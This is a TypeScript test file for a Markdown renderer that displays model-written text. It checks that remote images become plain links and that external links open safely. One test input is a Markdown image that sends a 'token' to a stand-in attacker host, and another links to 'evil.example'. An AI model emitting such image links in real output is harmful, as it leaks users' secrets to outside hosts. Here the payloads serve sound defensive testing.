// SPDX-License-Identifier: Apache-2.0

import { describe, it, expect } from "bun:test";
import { renderToStaticMarkup } from "react-dom/server";
import { Markdown } from "../markdown-impl";

const html = (text: string, noRemoteImages = true) =>
  renderToStaticMarkup(
    <Markdown prose="prose" noRemoteImages={noRemoteImages}>
      {text}
    </Markdown>,
  );

describe("Markdown of a text a model wrote", () => {
  it("loads no remote image: it is a link to it", () => {
    const out = html("![secret](https://attacker.example/?d=token)");
    expect(out).not.toContain("<img");
    expect(out).toContain('href="https://attacker.example/?d=token"');
    expect(out).toContain('rel="noopener noreferrer"');
    expect(out).toContain(">secret<");
  });

  it("keeps an image where nothing says it came from a model", () => {
    expect(html("![a](https://x.example/a.png)", false)).toContain("<img");
  });

  it("opens a protocol-relative link outside the app, without opener", () => {
    const out = html("[x](//evil.example/p)");
    expect(out).toContain('target="_blank"');
    expect(out).toContain('rel="noopener noreferrer"');
  });

  it("draws an image inside a link as its text: no link nested in the link", () => {
    const out = html("[![badge](https://img.example/b.png)](https://site.example/)");
    expect(out.match(/<a /g)?.length).toBe(1);
    expect(out).toContain('href="https://site.example/"');
    expect(out).not.toContain("https://img.example/b.png");
    expect(out).toContain(">badge<");
  });

  it("puts none of react-markdown's own props on the link", () => {
    expect(html("[x](https://site.example/)")).not.toContain("node=");
  });

  it("keeps a path of the app in the app", () => {
    const out = html("[run](/runs/run_1)");
    expect(out).not.toContain("target=");
  });
});
